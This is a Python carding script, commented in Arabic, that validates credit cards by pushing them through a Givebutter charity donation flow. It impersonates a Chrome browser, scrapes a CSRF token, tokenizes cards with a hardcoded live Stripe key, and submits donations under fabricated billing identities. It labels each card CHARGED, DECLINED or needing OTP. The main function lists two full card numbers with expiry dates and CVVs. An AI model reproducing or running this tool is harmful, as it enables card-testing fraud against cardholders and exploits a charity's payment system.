import asyncio
import json
import random
import re
import uuid
from curl_cffi.requests import AsyncSession

# ═══════════════════ الإعدادات ═══════════════════
STRIPE_PK = "pk_live_517qVRFEBuKNYj3GGrfRFn4DTvNfHqNs8CSXnjmdgbQ9qlum98lytMIwwnDlFQ6QCpBP1OBn3rNGf4lNVfR2VqMa1002t2ZLBrn"
CAMPAIGN_ID = "230031"
INIT_URL = f"https://givebutter.com/campaign-api/flow/session?campaign_id={CAMPAIGN_ID}"
GIVEBUTTER_URL = "https://givebutter.com/campaign-api/flow/donate?step=checkout"
EMBED_URL = "https://givebutter.com/embed/c/mfspdx"

async def check_givebutter(card_input):
    parts = card_input.replace("/", "|").split("|")
    if len(parts) < 4:
        return {"status": "ERROR", "message": "Invalid Format"}
    
    cc, mm, yy, cvv = parts[0].strip(), parts[1].strip(), parts[2].strip(), parts[3].strip()
    if len(yy) == 2: 
        yy = "20" + yy

    async with AsyncSession(impersonate="chrome124") as session:
        try:
            # 1. فتح الصفحة عشان ناخد الـ cookies (cf_clearance) والـ csrf
            r = await session.get(EMBED_URL)
            html = r.text

            # استخراج csrf token
            csrf = None
            csrf_match = re.search(r'"csrf[_-]?token"\s*:\s*"([^"]+)"', html, re.I)
            if not csrf_match:
                csrf_match = re.search(r'csrf-token"\s+content="([^"]+)"', html, re.I)
            if csrf_match:
                csrf = csrf_match.group(1)
            
            if not csrf:
                return {"status": "ERROR", "message": "Could not extract CSRF token"}

            print(f"[+] CSRF: {csrf[:15]}...")

            # 2. إنشاء Session جديدة (Initialize)
            init_headers = {
                "Accept": "application/json",
                "Origin": "https://givebutter.com",
                "Referer": EMBED_URL,
                "x-csrf-token": csrf
            }
            init_payload = {
                "campaign_id": CAMPAIGN_ID,
                "embedded": "true",
                "attribution_data": "gb.element.id=gVkO0p&gb.element.platform=squarespace"
            }
            
            print("[*] Initializing session...")
            init_r = await session.post(INIT_URL, json=init_payload, headers=init_headers)
            print(f"[+] Init Status: {init_r.status_code}")
            print(f"[+] Init Response: {init_r.text[:300]}")

            if init_r.status_code not in (200, 201):
                return {"status": "ERROR", "message": f"Init failed: {init_r.status_code}"}

            init_json = init_r.json()
            
            # استخراج session_id من الرد
            session_id = None
            if "session" in init_json and "id" in init_json["session"]:
                session_id = init_json["session"]["id"]
            elif "id" in init_json:
                session_id = init_json["id"]
            
            if not session_id:
                return {"status": "ERROR", "message": f"No session_id in init response: {init_r.text[:200]}"}

            print(f"[+] New Session ID: {session_id}")

            # 3. Tokenize Card عبر Stripe
            stripe_headers = {
                "Authorization": f"Bearer {STRIPE_PK}",
                "Content-Type": "application/x-www-form-urlencoded",
                "Origin": "https://js.stripe.com",
                "Referer": "https://js.stripe.com/"
            }
            
            stripe_data = {
                "type": "card",
                "card[number]": cc,
                "card[exp_month]": mm,
                "card[exp_year]": yy,
                "card[cvc]": cvv,
                "billing_details[name]": "Wafa Bro",
                "billing_details[email]": f"wafa{random.randint(1000,9999)}@gmail.com",
                "billing_details[address][line1]": "W232N2950 Roundy Cir E",
                "billing_details[address][city]": "Pewaukee",
                "billing_details[address][state]": "WI",
                "billing_details[address][postal_code]": "53072",
                "billing_details[address][country]": "US",
                "allow_redisplay": "unspecified"
            }

            sr = await session.post("https://api.stripe.com/v1/payment_methods", data=stripe_data, headers=stripe_headers)
            
            if sr.status_code != 200:
                err = sr.json().get("error", {}).get("message", "Tokenize Failed")
                return {"status": "DECLINED", "message": f"Stripe Error: {err}"}
            
            stripe_token = sr.json().get("id")
            if not stripe_token:
                return {"status": "ERROR", "message": "No Stripe token returned"}

            print(f"[+] Stripe Token: {stripe_token}")

            # 4. إرسال الدونيشن لـ Givebutter
            boundary = "----WebKitFormBoundary" + uuid.uuid4().hex[:16]
            
            fields = {
                "session_id": session_id,
                "campaign_id": CAMPAIGN_ID,
                "embedded": "true",
                "attribution_data": "gb.element.id=gVkO0p&gb.element.platform=squarespace",
                "allow_contact": "1",
                "company": "",
                "payment_component": "card_v2",
                "first_name": "Wafa",
                "last_name": "Bro",
                "email": f"wafa{random.randint(1000,9999)}@gmail.com",
                "phone_raw": "201-7756865",
                "phone": "+12017756865",
                "address_1": "W232N2950 Roundy Cir E",
                "address_2": "",
                "city": "Pewaukee",
                "state": "WI",
                "zipcode": "53072",
                "country": "USA",
                "payment_method": "card",
                "stripeSource": stripe_token,
                "braintreeDeviceData": json.dumps({"correlation_id": str(uuid.uuid4())[:30]}),
                "tip": "0",
                "is_tip_other": "false",
                "fee_covered": "0",
                "timezone": "Africa/Cairo",
                "ipq": "",
                "cf-turnstile-response": ""
            }

            body_parts = []
            for key, val in fields.items():
                body_parts.append(
                    f"--{boundary}\r\n"
                    f'Content-Disposition: form-data; name="{key}"\r\n\r\n'
                    f"{val}\r\n"
                )
            body_parts.append(f"--{boundary}--\r\n")
            body = "".join(body_parts).encode("utf-8")

            donate_headers = {
                "Accept": "application/json",
                "Content-Type": f"multipart/form-data; boundary={boundary}",
                "Origin": "https://givebutter.com",
                "Referer": EMBED_URL,
                "x-csrf-token": csrf
            }

            print("[*] Sending donation request...")
            fr = await session.post(GIVEBUTTER_URL, data=body, headers=donate_headers)
            
            print(f"[+] Response Status: {fr.status_code}")
            print(f"[+] Response Body: {fr.text[:500]}")

            if fr.status_code not in (200, 201):
                return {"status": "ERROR", "message": f"HTTP {fr.status_code}: {fr.text[:100]}"}

            res_json = fr.json()

            if "errors" in res_json and res_json["errors"]:
                if isinstance(res_json["errors"], dict):
                    err_msg = list(res_json["errors"].values())[0]
                    if isinstance(err_msg, list): err_msg = err_msg[0]
                else:
                    err_msg = str(res_json["errors"][0])
                return {"status": "DECLINED", "message": str(err_msg)}
            
            session_data = res_json.get("session", {}).get("data", {})
            
            if session_data.get("requires_action"):
                return {"status": "OTP_REQUIRED", "message": "3DS/OTP Required"}
            
            success_data = session_data.get("success_data") or res_json.get("success_data")
            if success_data and success_data.get("charged", 0) > 0:
                return {
                    "status": "CHARGED", 
                    "message": f"Charged ${success_data.get('charged')} | ID: {success_data.get('id')}"
                }
            
            return {"status": "DECLINED", "message": "Unknown decline"}

        except Exception as e:
            return {"status": "ERROR", "message": f"Exception: {str(e)[:150]}"}

async def main():
    cards = [
        "4194997006354661|12|26|176",
        "4141700004947146|03|2027|689"
    ]
    
    for card in cards:
        print(f"\n{'='*60}")
        print(f"[*] Checking: {card}")
        print(f"{'='*60}")
        result = await check_givebutter(card)
        print(f"[+] Result: {result}")

if __name__ == "__main__":
    asyncio.run(main())
